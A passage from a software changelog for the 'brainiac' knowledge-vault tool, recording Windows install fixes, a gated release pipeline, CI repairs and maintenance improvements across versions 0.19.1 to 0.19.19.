  `main` run since 2026-07-10 (run 30505223063): `brain rebuild` succeeded on a
  real Windows runner — the 0.19.18 `fcntl`/fsync fixes proving themselves — and
  then `brain search --json` exited 3 from the FROZEN one-dir bundle. The step
  captured the CLI's own error into an unprinted `$out` and died under `set -e`,
  so the signal said "exit code 3" and nothing else. It now prints whatever came
  back before failing. Scope: the frozen PyInstaller bundle only; the `pip
  install` path is verified working on real Windows (the 0.19.18 pilot install
  returned classified search hits). Root cause found — see the cp1252 entry
  above; the "bundle only" scope was wrong.
- **A red bundle step hid the installer check.** The new PowerShell 5.1
  `install.ps1` job step never ran, because the bundle smoke failed first and
  nothing marked the step independent. It is now `if: always()` — it exercises
  the PyPI install path and has no dependency on the frozen build.
- **`publish_public.py`: four more faults, all found by publishing 0.19.19 with
  it.** Each reported a COMPLETED act as a failure — the dangerous direction,
  because the obvious next move is to re-publish a permanent version.
  - **The artifact-integrity check cried tampering on a healthy release.** It
    compared archive bytes, but neither wheels nor sdists are reproducible by
    default (entries carry mtimes and an ordering), so a resumed run that rebuilt
    its artifacts always saw a different hash than the upload it was verifying.
    Checked by hand on 0.19.19: all 96 wheel members were byte-identical to a
    rebuild from the tag. It now compares member by member, and still fails
    loudly on genuinely altered contents (tested against a modified member and an
    added one).
  - **Index read-after-write lag read as a failed release.** Every index and
    registry serves reads from a cache that trails its own upload, so the first
    check after a successful upload can 404. One `_poll` helper now backs the
    TestPyPI install, the PyPI download and the npm view; twine uploads carry
    `--skip-existing` so a resume cannot die on "file already exists".
  - **`sys.executable -m pip` is not always available.** Under `uv run` the
    launcher has no pip, so verification failed with "No module named pip" AFTER
    a successful PyPI upload — and the new retry loop dutifully repeated it for
    five minutes. Every pip call now comes from a throwaway venv, which ensurepip
    always populates.
  - **The final phase failed over a channel the operator had skipped.** With npm
    deliberately deferred, post-verify still probed `npx brainiac-install@<ver>`,
    which cannot resolve — so a release whose PyPI and public-git legs both landed
    ended on a red phase. It now reports the gap and says which channel is still
    on its previous version.
  - **The resume guard was boolean where the question has three answers.**
    `--from pypi` resumes INTO the upload phases, where the version may or may not
    already be published and neither state is evidence of a problem; `--from npm`
    resumes PAST them, where absence is the anomaly. One flag got both directions
    wrong in turn.

## [0.19.19] — 2026-07-30
### Fixed
- **Windows install, second pass: four bugs found by an enterprise pilot install
  of 0.19.18 on a real Windows machine.** The install worked; these are what it
  hit along the way. Ranked by how quietly each one hurts.
  - **Cowork staging silently produced a non-semantic snapshot.**
    `tools/cowork_workspace_install.sh` hardcoded `HOST_PY="python3"` and, when
    that or `~/.brainiac/venv` was missing, printed a warning and CARRIED ON. On
    Windows both are absent — a python.org install provides `python`/`py`, never
    `python3`, and a `pip --user` install has no venv — so the snapshot was built
    with HASH (non-semantic) vectors and VM search quality became effectively
    random, with nothing surfacing it. The interpreter is now resolved across
    `$BRAIN_HOST_PY`, the venv (POSIX + Windows layouts), `python3`, `python` and
    `py -3`, each asked for its own `sys.executable` so a two-word launcher still
    resolves to one path, and the run **fails closed** unless the chosen
    interpreter can import onnxruntime + tokenizers.
    `BRAIN_ALLOW_HASH_SNAPSHOT=1` is the deliberate, loudly-labelled opt-out.
  - **No `.gitattributes`, so Windows clones came out CRLF.** Git's default
    `core.autocrlf=true` rewrote the working tree, and `package_clients.py`
    anchors frontmatter on `^---\n` — so every `SKILL.md` read as "no
    frontmatter" and Cowork staging aborted mid-script. Fixed at the checkout
    (`* text=auto eol=lf`, which the clean-room export ships) rather than
    per-parser; the frontmatter regex also accepts CRLF now as a second line of
    defence.
  - **`install.ps1` printed a PATH that does not exist.** Windows PowerShell 5.1
    re-quotes native-command arguments without escaping embedded double quotes,
    so `sysconfig.get_path("scripts", "nt_user")` reached Python as bare names
    and died with `NameError`; the code fell through to a hand-built
    `<user-base>\Scripts`, which on Windows is missing the version segment. The
    probe is now quote-free (`site --user-site`, whose parent + `\Scripts` is the
    real directory), and it warns if `brain.exe` is not actually there.
  - **`brain status` reported `embedder: pending` forever — on every fresh
    install, every OS.** `model_cache_ready()` probed the cache without the
    pinned revision, so huggingface_hub resolved the default `main` and needed a
    `refs/main` file that only exists when something downloaded by branch name;
    pinning to a commit SHA writes `snapshots/<sha>` and no ref. A fully
    populated 465 MiB cache therefore read as absent, and the remedy the line
    printed (`warmup` then `sync`) could never clear it. Only a legacy cache
    carrying a stale `refs/main` masked this, which is why no existing machine
    showed it. Retrieval was never affected — `brain doctor` runs a real embed
    and was truthful throughout.
- **`publish_public.py` named only some of the failing tests.** Its failure text
  was the last 3 lines of pytest output, so a 4-failure run reported 2 names and
  the diagnosis started on the wrong test. It now lists every `FAILED` line with
  the count line last.
- **The Windows CI signal could never refresh itself.** `distribution-matrix.yml`
  (plus `codeql.yml` and `supply-chain.yml`) filtered pushes to `branches:
  [master]`, but the clean-room export repo — the only place a Windows runner
  ever executes them — uses `main`. So no release push has triggered the matrix
  since 2026-07-10, every run visible since came from a dependabot branch, and
  that is the real reason a genuine Windows failure read as dependabot noise for
  six days. All three now list `[master, main]` (as `skill-mirror-sync.yml`
  already did), and a test fails on any push-triggered workflow that lists only
  one of them.
- **CI could not see either PowerShell bug.** Every Windows step in
  `distribution-matrix.yml` runs `pwsh` (PowerShell 7), which parses BOM-less
  UTF-8 and passes quoted arguments intact — so both the 0.19.18 em-dash bug and
  the PATH-probe bug above were structurally invisible to it. A new job step runs
  `install.ps1` under `shell: powershell` (5.1 specifically): parse-check first,
  then a real install, then `brain --version` against the entry point it actually
  produced.
- **`publish_public.py` could not finish a 2FA npm publish, and could not resume
  past an upload it had already done.** Both found by running the pipeline for
  real on 0.19.18.
  - npm decides how to do two-factor by asking whether stdout is a terminal: on
    a TTY it prints a click-to-authorize URL, and with no TTY it refuses
    outright (`EOTP`). A harness-driven run is never a TTY, so the publish was
    unreachable — and a relayed authenticator code is useless because it expires
    before a run reaches the publish step. `npm publish` now runs on a
    pseudo-terminal (`_run_pty`) with `--auth-type web`, streaming output as it
    arrives so the URL is visible in a tailed log, answering the "Press ENTER"
    prompt itself (the browser round-trip is the human gate, not the keypress),
    and failing with the URL quoted if it still cannot authorize.
  - `--from npm` (or any phase past the upload) re-ran the preflight, which
    refuses a version already on PyPI — so every post-upload resume dead-ended
    on the one guard that must not block it. Preflight now takes
    `expect_published`, set from the resume point: past the pypi phase, the
    version being on PyPI is required, and its ABSENCE is the error.

## [0.19.18] — 2026-07-29
### Added
- **`tools/publish_public.py` — guarded one-command public release pipeline**
  (runbook §7.10, owner decision 2026-07-30, amending the "publishing is never
  scripted" rule). It orchestrates §7.6→§8 — tag cross-check, throwaway
  worktree at the tag, full suite, clean-room export, contamination gate with
  a mandatory scanner self-test (a planted canary must be caught before any
  all-clear counts), sdist built from the export and re-scanned, Windows CI
  signal as a hard gate, TestPyPI→PyPI→npm→public-git with clean-environment
  verification after each — while every irreversible act stops at an
  interactive gate requiring the operator to type the exact version.
  Structural guarantees: nothing reads the dev working tree (the v0.19.17
  near-miss class), no credential is ever read or probed, the public push
  happens from a fresh temp clone and the `disabled-public-DO-NOT-PUSH`
  remote is never touched (asserted by tests against the pipeline source).
  Each phase appends to `_evidence/releases/publish-<version>.md`, so an
  aborted run leaves a truthful partial transcript; `--from <phase>` resumes
  without re-running completed uploads.
- **`/publish-release` project skill + harness consent for the pipeline.**
  The skill sequences the whole release (bump → scoped commit → tag →
  dry-run → one owner decision card → gated execution → report). To make
  in-session consent work without a terminal, `publish_public.py` gains
  `--confirm <act>` (repeatable, one flag per approved act — deliberately
  no confirm-everything) requiring `--consent-note`, recorded per gate in
  the evidence transcript; a headless run reaching an unconfirmed gate
  refuses instead of prompting into the void.

### Fixed
- Release dry-run suite: the three `restage_workspaces` tests no longer depend
  on the gitignored `dist/cowork-skills` build output — they failed only in a
  clean worktree at the tag (exactly where the pipeline runs them), passing in
  a dev checkout by luck of the local build state.
- **Native Windows install never completed, and failed silently.** Reported by
  an enterprise pilot user on 2026-07-29 against 0.19.11. Three independent I/O
  portability bugs combined into the worst possible shape: `brain init`
  reported success, the index was never written, and `brain search` returned
  zero results with no error anywhere.
  - `install.ps1` carried 20 em-dashes with no BOM. Windows PowerShell 5.1
    reads a BOM-less file as ANSI, turning each one into three characters
    ending in a closing curly quote — which terminates a string mid-file and
    makes the script fail to parse before a single line runs. Every shipped
    `.ps1` is now pure ASCII, including the `packaging/windows/intune/`
    scripts a managed rollout depends on, and a test enforces it. GitHub's
    Windows runners use `pwsh` 7 and read UTF-8 correctly, so CI could never
    have caught this class.
  - `lock.py` imported `fcntl` with no platform guard and used `os.O_CLOEXEC`
    / `os.pwrite`, none of which exist on Windows, so `brain rebuild` died
    with `ModuleNotFoundError` before doing any work. Windows now locks a
    sentinel byte via `msvcrt` at a high offset — deliberately NOT byte 0,
    because Windows byte-range locks are mandatory rather than advisory and
    locking the holder JSON would make `current_holder` read back empty.
  - `_finalize_rebuild` fsynced a fd opened `O_RDONLY` (Windows requires a
    writable handle) and opened a directory as a fd (impossible on Windows),
    failing with `[Errno 9]` *after* every note had been indexed. The staging
    DB fd is now opened `O_RDWR`; the directory fsync is POSIX-only, and
    `os.replace` remains atomic on NTFS without it.
- **`brain init --full --apply` reported a successful install with a broken
  index.** A failed index build was treated as a soft degradation and left the
  `ok` verdict true, so the CLI exited 0. An attempted-and-failed build is now
  a hard failure — `--apply` promises the seeded notes are searchable.
- **An ordinary PyPI install was misdetected as a staged Cowork VM copy.**
  `looks_like_vm_stage` tested for the ABSENCE of `tools/` and
  `pyproject.toml`, which is equally true of any wheel in site-packages, so
  `brain doctor` ran the VM leg on every pip/uv/pipx install — telling a
  Windows laptop user to "run `brain doctor` on the host Mac" and diagnosing a
  Cowork workspace that did not exist. Detection is now the positive `.brain/`
  path signal, with site-packages explicitly treated as a host install.
- **The overlay was indexed as knowledge.** `vault/overlay/` holds the owner's
  personalization layer (voice/brand/keywords/people and COS settings files),
  which carries `overlay_type:` and never `classification:` — so every one of
  those files was indexed AND ranked MNPI. A fresh `brain init` indexed 8
  notes of which 4 were config. `scan_vault` now skips the overlay entirely,
  same posture as `.brain/`.
- **The Windows scheduled task was never registered.** `register_tasks.py`
  only ever printed a command for the Windows leg — one carrying a
  Mac-authored excuse ("Windows leg cannot be driven from this Mac host") and
  a repo-relative script path that a PyPI install does not have. `--apply` now
  registers the task via the wheel-shipped script, symmetric with the macOS
  leg, using `-ExecutionPolicy Bypass` scoped to that process only.
- **The installer's PATH hint pointed at a directory that does not exist.**
  It hand-built `<user-base>\Scripts`; the real Windows path carries a version
  segment (`...\Python313\Scripts`). It now asks Python via
  `sysconfig.get_path("scripts", "nt_user")`.
- **The embedding model had three different published sizes.** The guide said
  ~465 MB, `brain status` said ~300 MB, and the download bar said 487 MB.
  Measured from a populated cache: 465 MiB on disk, which decimal-MB UIs
  report as ~487 MB. The ~300 MB figure was an unchecked planning estimate.
  All surfaces now state `~465 MiB (~487 MB)`.
- **Managed mode could bake a dead private key into the launchd plist.** Under
  `BRAIN_MANAGED=1` the engine ignores `BRAIN_AUDIT_KEY_PEM` entirely, so
  writing it into the `.plist` left a private key in a plaintext file that
  nothing would ever read. `install-brief-mac.sh` now refuses to bake it in
  managed mode. The Windows task never carried key material.

### Added
- `tests/test_windows_portability.py` — guards for every class above. These
  FAULT-INJECT Windows semantics (`os.name` forced to `nt`, a stand-in
  `msvcrt`, `os.open`/`os.fsync` raising exactly what Windows raises) rather
  than grepping for the fixed spelling; each one fails against the pre-fix
  code. They run in the ordinary `pytest -q` release gate.
- Documented, in `docs/release-runbook.md` §7.8, why the Windows acceptance
  checklist is not optional: the `distribution-matrix` workflow DID catch the
  `fcntl` bug on 2026-07-23, on dependabot branches where the failures were
  read as noise, six days before a pilot user hit it. The runbook now names
  the search-returns-results step as the decisive check and requires reading
  that workflow's latest run before publishing.
- `docs/managed-deployment-runbook.html` now states the per-user audit-key
  answer up front: each endpoint self-provisions a create-if-absent Ed25519
  key into its own OS keystore (verified working under `BRAIN_MANAGED=1`), so
  no private key transits the deployment pipeline. Central issuance stays
  available for policy, with its trade-off stated. The obsolete "hand-edit the
  generated task until `register_tasks --managed` ships" instruction is gone.
- The install guide's Windows section now covers the default `Restricted`
  ExecutionPolicy, and no longer tells users to run a repo script they were
  never asked to clone.

## [0.19.17] — 2026-07-29
### Fixed
- **Release exports no longer embed an owner-private legacy path mapping.**
  The established-path evaluation accepts that optional mapping from an
  external JSON file, keeping the public release deterministic and clean.

## [0.19.16] — 2026-07-29
### Added
- **ADR-0008 retrieval identity and observability release.** Hybrid search now
  documents and ships the exact alias/title RRF leg, collision-aware
  `evidence`/`create_safety`, egress-safe `search --explain` and `diagnose`,
  host-only query capture/replay under app-data `query-log/`, honest
  `vault_same` vs `drift_or_mixed` replay classes, and the immediate
  `BRAIN_EXACT_LEG_ENABLED=0` rollback switch. `AGENTS.md`,
  `docs/substrate-spec.md`, `docs/glossary.md`, and CLI help now describe the
  contract where agents and operators actually read it.

## [0.19.15] — 2026-07-27
### Fixed
- **The version-chain fold raised owner alerts that had no owner action behind
  them.** `version_family_key` strips one leading capture-date prefix so
  re-captures of a document line up — which also merges genuinely INDEPENDENT
  series, and then the linear (number, date) sort invents an order that isn't
  real. Measured 2026-07-27 on a live vault, two shapes: one family held
  `…-v2` three times (three separate captures months apart) and the computed
  chain linked v1 → v1 and ran BACKWARDS in time (the later v1 superseded by
  the earlier v2); another had distinct numbers but numbers and dates
  disagreed (a mid-sequence version dated two months BEFORE its neighbours)
  plus two live heads. Only the conflict freeze saved them — and
  it then re-reported them as owner action on every run, even though the
  MANUAL chains were already correct. A family is now chained only when its
  order is unambiguous (version numbers distinct AND dates non-decreasing as
  numbers rise); ambiguous families skip into `skipped_ambiguous`, which is
  informational and never action-required. `skipped_conflict` keeps its
  original meaning: an orderable family whose manual chain disagrees, which
  IS a human call. Measured effect on that vault: 32 families → 13 still
  chain (all already correct), 19 skip quietly, 0 owner alerts.
  (`maintenance.auto_version_chains`)

## [0.19.14] — 2026-07-27
### Fixed
- **`hot.md` grew without bound, so its soft cap was unenforceable.**
  Aged entries carrying an `**Owner input needed` line were exempt from
  rotation *unconditionally*, and nothing ever cleared that marker — a live
  `hot.md` sat at 60 KB (2x the 32 KB cap) with 47 of 51 blocks exempt, some
  20 days old. Unresolved blocks are now PREFERRED-kept, not kept forever:
  once the aged+resolved ones are gone, they rotate too, oldest first, until
  the file fits. Recent entries are still never rotated, so a freshly-raised
  owner question always stays live, and rotation archives (never drops) with
  the idempotency-key line intact. (`maintenance.rotate_hot_md`)
- **The retro fold re-filed engine-feedback prompts for defects already
  fixed, and re-opened ones the operator had resolved.** Prompt files were
  keyed on the RUN DATE while `hot.md` is append-only history, so the entries
  proving a signature never disappear and each run minted a fresh filename —
  `absolute-paths` (fixed 2026-07-13) and `duplicate-findings` (fixed
  2026-07-20) were still being filed off unchanged 07-10/07-12 entries, and
  moving a prompt to `resolved/` did not stop it. Prompts now carry an
  evidence fingerprint and de-dup across both the open queue and `resolved/`;
  genuinely new evidence still files. Signatures whose evidence is a
  fluctuating measurement (`hot-md-bloat`) fingerprint on the signature alone.
  (`retro.evidence_fingerprint`, `BrainCore.retro`)
- **COS batch backpressure was silent.** The one-broker-slot rule (ing-02) is
  correct, but proposals claimed while a batch is open were invisible: two
  sat unseen for two days behind an unanswered batch. `enqueue_batch` now
  reports the held-back ids and `maintain` logs them to `hot.md`, keyed on the
  distinct waiting set so an unchanged queue isn't re-reported hourly.
  (`cos.enqueue_batch`, `BrainCore.maintain`)

## [0.19.13] — 2026-07-25
### Fixed
- **`doctor` reported an engine-version mismatch in the wrong direction, and a
  four-day stale pin was the cost.** `check_host_venv` compares the installed
  venv against `ssot` — the version of the engine *running* the check — so a
  mismatch has two opposite causes and two opposite fixes. Both read the same.
  Measured: the hourly `brain-nightly`'s `$BRAIN_BIN` was pinned to
  `dist/engines/brainiac-0.19.9` while the venv held `0.19.12`; doctor emitted
  `installed 0.19.12 != SSOT 0.19.9` and prescribed `/brainiac-update`, which
  would have "upgraded" a venv already three versions newer. The pinned engine
  ran stale for four days with no other signal, and every `src/brain` fix in
  that window was absent from the scheduled job. The `installed > ssot` branch
  now says the RUNNING engine is behind, names `$BRAIN_BIN` and the launchd
  plist as where the pin lives, and says explicitly not to run
  `/brainiac-update`. `_version_tuple` compares numerically — `0.19.9 <
  0.19.12` is precisely the ordering a string compare inverts.
- **`run_doctor_vm` judged the staged vendor ABI against the running
  interpreter.** The `.brain/vendor` tree is staged to be imported by the
  Cowork VM's pinned 3.10 and by nothing else, so a host-side `brain doctor`
  compared correctly-staged cp310 wheels against the host's 3.14 and reported
  STALE ("the vendored wheels cannot import here"). That false verdict is what
  `health-latest.html` publishes and what the chief-of-staff brief header reads
  per contract, so a false engine-health banner rode out to a morning brief on
  an otherwise clean run. Now judged against `_VM_PYTHON`, matching the
  `run_doctor()` call site; a genuine cp311-for-3.10 mismatch — the 2026-07-18
  ten-run `EmbedderUnavailable` outage — still gates.
- **`tests/test_concurrency.py` was testing the harness, not the lock.** Every
  spawned child now gets `PYTHONPATH` via a shared `_child_env()`. `brain` is
  importable only through `conftest`'s in-process `sys.path.insert`, which
  subprocesses never inherit, so all five two-process writer-lock tests were
  dying on `ModuleNotFoundError` and reading as lock failures.

## [0.19.12] — 2026-07-25
### Fixed
- **`brain update` v2 — one-command, all-platform, self-applying (ADR-0005
  amendment).** A live `--dry-run` proved the pipeline mis-resolved its inputs
  on a wheel+checkout install and silently degraded on six surfaces. Fixed at
  the root:
  - **Shared resolver** — `doctor.marketplace_install_location()` reads
    `known_marketplaces.json → installLocation`, the one already-persisted
    pointer to the engine checkout. It now backs `marketplace_dir`, the
    `repo_root` retry (a wheel install no longer mis-reports "installed engine,
    no checkout"), and the installed-plugin rows (a directory-source
    marketplace is no longer read as "not installed"). RC1/RC3/RC4.
  - **Sixth install channel** `venv-wheel` — a plain wheel in `~/.brainiac/venv`
    is no longer misdetected as `editable-checkout` (disambiguated on the
    `__editable__*.pth` marker); it upgrades IN-VENV, never `pip install -e`.
    RC2.
  - **`resolve_engine_source`** — honest fallback chain ending in `None`
    (deleted the nonexistent `~/brainiac` last resort); dist-rebuild + Cowork
    re-stage skip cleanly when no checkout is resolvable. `_venv_bin` helper
    fixes the Windows `Scripts\*.exe` path. RC1.
  - **Auto-apply (owner decision 2026-07-25)** — the hourly `brain-nightly`
    host broker applies a newer version unattended, with safety rails:
    attempt-once-per-version, writer-lock-aware clean defer, and post-update
    verify (after-doctor all-current + a real query embed) as the gate. Writes
    `~/.brainiac/update-state.json`. RC5.
  - **Session-start banner** — `scripts/brainiac-alerts.sh` reads the marker
    (file-only, no engine call/network) and says when an update applied,
    failed, or is available.
  - **VM self-test as product** — `scripts/vm-selftest.sh` (un-fakeable
    PASS/FAIL retrieval check) staged into every workspace at
    `<vault>/.brain/vm-selftest.sh` (0755).
  - **Cowork residue line** printed ONLY when the Desktop plugin store is
    actually stale (RC6 stays a detected+verified one-click, not remembered).

## [0.19.11] — 2026-07-22
### Fixed
- **Capture-inbox trust boundary hardened (codex 2026-07-22).** The drain
  now stamps `provenance.trust: untrusted` on every draft unconditionally —
  a file written straight into the inbox (bypassing `draft-capture`'s
  additive stamp) can no longer omit or forge the stamp. And auto-dedup
  gained a trust guard: a `status: draft` / untrusted-provenance note is
  never allowed to automatically retire a trusted note (canonical selection
  keys on attacker-writable frontmatter dates); trust mismatches are counted
  and left for a human, like classification mismatches. Unreadable notes
  fail closed as untrusted.

### Changed
- **Docs clarity pass ahead of external review.**
  Fixed stale claims that contradicted the shipped v0.19.x reality:
  `SECURITY.md` no longer says "no public release yet / 0.3.0"; the four
  reader-facing HTML docs (architecture / security / install-guide /
  managed-runbook) now say v0.19.10, and the deployment-authorization memo
  states its evidence base ("assessed at v0.16.0") explicitly instead of
  implying freshness; `second-vault.md` + `plugin-distribution.md` updated
  for the implemented per-vault task labels (`com.brainiac.nightly.<id>`,
  legacy shared-label migration); model naming unified to
  multilingual-e5-small (~465 MB) across AGENTS.md, substrate-spec,
  corpus-migration, and the Cowork docs; `cowork-windows-install.md`
  reframed as the frozen-ELF fallback lane (staged pure-Python is primary)
  and `cowork.md` updated for the CLAUDE.md auto-load channel;
  app-layer-encryption claims corrected to backups-only in
  classification-scheme + substrate-spec; security-overview gained acronym
  expansions, a glossary link, an explicit reads-are-not-logged statement,
  and an npm-bootstrap supply-chain note; README gained a real PowerShell
  Windows block and a link to install-guide.html; glossary gained
  WAL/FDE/EDR/ZDR/VirtioFS.
- **The clean-room export no longer carries `dist/cowork-skills/*.skill`.**
  The exporter regenerated the 13 Cowork bundles and copied them in as a
  deliberate "one gitignored exception" — but the public repo's own
  `.gitignore` carries `dist/`, so `git add -A` dropped them on all twelve
  releases and nobody noticed, because they are build output:
  `tools/cowork_workspace_install.sh` rebuilds them from source on every
  stage (deliberately, not only-if-absent), and both the packager and the
  SKILL.md sources ship publicly. Shipping prebuilt zips would only
  reintroduce the stale-bundle bug class that v0.10.5 had to fix. The export
  contract is now simply "nothing gitignored, no exceptions" — 342 files
  becomes 329, and `tests/test_export_cleanroom.py` asserts the stronger
  invariant instead of the allowlist.

## [0.19.10] — 2026-07-21
### Added
- **COS migrated to Codex + native-ui mail lane hardened (kernel v5.7→v5.11).**
  Mutation-lane election (`rest | native-ui`) per run with convid-keyed undo
  and a per-lane undo canary; shadow-run obligation so the promotion bar can
  actually be met; native-ui mechanics hardening (keyboard banned wholesale
  on the OWA list, submenu-render confirmation + Deleted-Items absence check
  in every move verification, bulk work routed to sender-scoped). v5.10 adds a
  body-level deadline/response-request screen to aged-read archive eligibility;
  v5.11 expires COS-authored reply drafts unsent >14d (presumed rejected,
  ledgered and discarded by the nightly) so machine drafts stop conferring
  draft-protection on their threads — dual-signal identification, any doubt
  means the owner's draft and it stays untouchable.

### Fixed
- **Clean-room export no longer ships operator-specific paths.**
  `scripts/brain-retrieval-watch.sh` now requires `BRAIN_VAULT` instead of
  defaulting to the author's vault, `scripts/com.brainiac.retrievalwatch.plist`
  became a placeholder template matching `brain-brief-mac.plist`
  (`SCRIPTS_DIR`/`VAULT_PATH`/`HOME_DIR`), and `.codex/hooks.json` resolves its
  hook scripts via `$(git rev-parse --show-toplevel)` (the pattern from Codex's
  own hooks docs) rather than an absolute path — those hooks were inert for
  every user but the author.
- **Structural guard against the same class of leak** — `tests/
  test_export_cleanroom.py` now fails if any exported file contains the running
  operator's `$HOME`, denylist-free, so this can't recur silently.
- **graphreport XSS** — unicode-escape the payload before splicing it into HTML.

## [0.19.9] — 2026-07-21
### Added
- **LNK-02: dailies born chained.** The nightly daily-note fold links
  [[daily-<yesterday>]] when it resolves — machine-created dailies stop
  minting one wikilink-orphan per day.
- **LNK-03: structural guard against future unlinked note creators.**
  (a) A convention registry + mechanical discovery test: every call site of
  the write_note choke point must declare its linking policy
  (autolinked/chained/exempt-with-reason) or CI fails — the next fold cannot
  ship born-orphan notes by accident. (b) A daily knowledge-layer orphan
  counter (~11ms) persisted to every health-history row, with
  sustained-growth escalation ($BRAIN_ORPHAN_SUSTAINED_GROWTH, default +5
  over 7 days) to one weekly-keyed hot.md line; health-report trend gains
  the daily column.

## [0.19.8] — 2026-07-21
### Added
- **LNK-01 capture-time auto-linking.** Notes entering through the automated
  paths (ingest, transcript ingest, workspace sweep, draft promotion) are
  born linked: transcripts gain [[attendee]] links when a full-name match to
  an existing person note exists (accent-folded, reusing the COS matcher;
  never bare first names), swept documents link their origin when
  unambiguous. Zero matches => note lands exactly as before; a linking
  failure never blocks a capture. `$BRAIN_AUTOLINK=off` disables.
### Fixed
- **graph-report isolated-notes target scoped to the knowledge layer** —
  raw/ sources, working files, and deliberate fixtures carry no linking
  obligation and no longer redden the bar; the whole-vault count remains in
  the payload as diagnostics.

## [0.19.7] — 2026-07-21
### Changed
- **graph-report targets recalibrated to sourced benchmark bands** (owner
  request). Point-perfection targets (100%/0) are replaced by
  excellent/acceptable bands drawn from cited external evidence (Zettelkasten
  practitioner vault analyses, giant-component network literature, MDM
  duplicate-rate benchmarks), each carrying a source + confidence label
  (community heuristic / analogical / strong). Island count replaced by
  giant-component share as the fragmentation signal; exact-duplicates now a
  rate; near-dup stays trend-only (no citable basis — none invented). The
  aspirational vault-convention ideals remain visible as dashed ticks.

## [0.19.6] — 2026-07-21
### Added
- **`brain graph-report`.** The 3D graph + semantic explorer is now an engine
  verb: packaged WebGL template + live-data payload (live notes only, 3-comp
  PCA, diagnostics, traceable targets, freshness banner), regenerated
  automatically after every graphify build and with the weekly graph_hygiene
  fold. Host-broker only; degrades to link-view-only if embeddings are
  unavailable. The health report links it ("Open graph explorer" + graph
  generation/build date).
- **graph_hygiene first-run seeding** locked in by regression test: a vault
  with no prior state runs the fold on the next daily pass regardless of
  weekday, so the health surface carries graph metrics immediately after
  install/upgrade.

## [0.19.5] — 2026-07-21
### Added
- **DDP-01 high-confidence auto-dedup** (owner ruling 2026-07-20, automation
  expansion). The nightly fold auto-supersedes sha256-identical-body note
  pairs — same classification/zone/type required, recurring-artifact patterns
  excluded, capped per run (`$BRAIN_AUTODEDUP_MAX_PER_RUN`, default 10), every
  retirement through the audited reversible supersede path. Classification
  mismatches are never automated; stats land in maintain-state +
  health-history, hot.md logs only when something happened.
- **Monthly retrieval-quality watch** (`scripts/brain-retrieval-watch.sh` +
  plist template). Deterministic golden-set capture gated non-inferior
  against a stored baseline; regression escalates via hot.md + notification
  pointing at on-invoke `/autoresearch` (tuning itself stays unscheduled per
  that skill's contract).
- **Weekly synthesis link budget.** The Sunday session works the top
  `$BRAIN_SYNTHESIS_LINK_BUDGET` (default 25) link-candidate pairs plus
  graph_hygiene-logged orphans, genuine-relations-only.

## [0.19.4] — 2026-07-20
### Fixed
- **Doctor from an installed engine.** Repo-drift surfaces (version SSOT,
  committed stamp, dist COMPAT, plugin manifests) resolved `repo_root` inside
  site-packages on any installed engine and returned gating UNKNOWNs — every
  health report generated by a pinned engine read falsely DEGRADED. They are
  now NOT_DETECTABLE with an explanatory row, and drift comparisons fall back
  to the running engine's own version.

## [0.19.3] — 2026-07-20
### Added
- **`brain health-report`.** One static, self-contained HTML health page
  (verdict banner, act-now section, maintain-branch table, index/snapshot
  stats, 14-day trend) rendered from existing state at the end of every
  non-dry `maintain` run and on demand; host-broker only; linked from the
  chief-of-staff morning brief.
- **`graph_hygiene` weekly maintain fold.** Wednesday-gated branch computing
  knowledge-layer wikilink orphans (generated maps excluded), dangling link
  targets, and island count; persists to maintain-state + health-history,
  renders a health-report section, and escalates orphan growth past
  `$BRAIN_GRAPH_ORPHAN_GROWTH_MAX` into a hot.md log line.
- **`vm-doctor` kernel skill.** In-Cowork (VM-leg) health/version diagnosis:
  session bootstrap + the three read-only probes + one VERSION-READY verdict.
### Fixed
- **`supersede` now takes the single-writer lock.** Its signed writes ran
  unprotected, silently blocking minutes under a concurrent `sync`; it now
  gets the same bounded wait + holder-naming refusal as every other writer.
- **`get_vectors` SQL `IN`-clause batching.** Unchunked parameter lists blew
  SQLite's variable limit on ~2.5k-note vaults, crashing `graphify` dry runs;
  failed graphify builds are also now visible in maintain-state, not just a
  marker file.
- **`brain integrity` boilerplate caveats.** Near-dup pairs matching
  recurring-artifact patterns (transcripts, daily templates, generated
  reports) carry a machine-readable `caveat` so consumers don't mistake
  template similarity for duplication (still always reported).
- **Doctor/report calibration.** `check_vendor_abi` ignores `_retired-*`
  quarantine dirs; health-report reserves BROKEN for maintain escalation,
  keeps short writer-busy skip streaks silent per the s05 contract, and
  dedups doctor rows across duplicate registry entries.
- **Writer-lock error honesty.** `WriterLockBusy` labels holder metadata as
  best-effort (stale metadata possible) instead of asserting it as fact.

## [0.19.2] — 2026-07-20
### Fixed
- **Index write concurrency.** `brain` writes now go through a bounded
  retry-with-backoff helper (`dbretry.py`) plus a single-writer `flock` lock
  around index writes (`lock.py`), closing the window where a concurrent
  `sync`/`rebuild`/`maintain` could corrupt the sqlite index or race on the
  WAL (CC-01/CC-02).
- **Resumable rebuild.** `rebuild` now commits per-batch instead of in one
  giant transaction (RB-01), and a killed/interrupted rebuild resumes from
  its partial staging DB via resume metadata + a manifest instead of
  restarting from scratch (RB-02) — the rebuild path that previously
  destroyed this vault's index on interruption is now safe to kill and
  resume.
- **Progress observability.** `rebuild`/`sync`/`warmup`/`graphify` now emit
  TTY-gated human progress lines and `--json` machine progress events
  instead of running silently for the full duration (OB-01/OB-02).
- **Maintenance liveness + failure escalation.** `brain maintain` now
  tracks liveness on `last_run` and escalates loudly — a banner plus a
  notification — once failures reach the existing `doctor` >=2-failure
  gate, instead of failing silently until someone happens to run `doctor`
  (ES-01).

## [0.19.1] — 2026-07-20
### Fixed
- **Synthesis headless run hardening** (`brain-synthesis.sh`): default
  max-turns raised 60→120 (the 08:00 run died `error_max_turns` at 61),
  allowlist widened to the read-only diagnostics the watchdog prompt
  requires, and an immediate notification ping fires on any non-zero exit
  instead of waiting for the >8-day watchdog.
- **Fold hygiene.** `hot.md` rotation (`rotate_hot_md()`): aged resolved
  blocks archive past 32 KB while open owner questions never rotate.
  Promote-scan findings are deduplicated by a content hash of the candidate
  set instead of the run date, and hot-log entries relativize
  vault-absolute paths.
- **Vendor ABI pin.** `vendor_semantic_deps.py` pins the Cowork VM
  interpreter (`VM_PYTHON=3.10`) and a wheel-tag guard refuses
  non-cp310/abi3/pure wheels (a cp311 wheel caused a 10-run
  EmbedderUnavailable outage); `brain doctor` gains a vendor-ABI row that
  names the mismatch ("vendor is cpXYZ but interpreter is 3.10") on both
  VM and host legs.
- **COS behaviour report** excludes legacy content-rejoin rows and
  verdict-unjoined rows from both sides of the consistency/contradiction
  rates.

## [0.19.0] — 2026-07-19
### Added
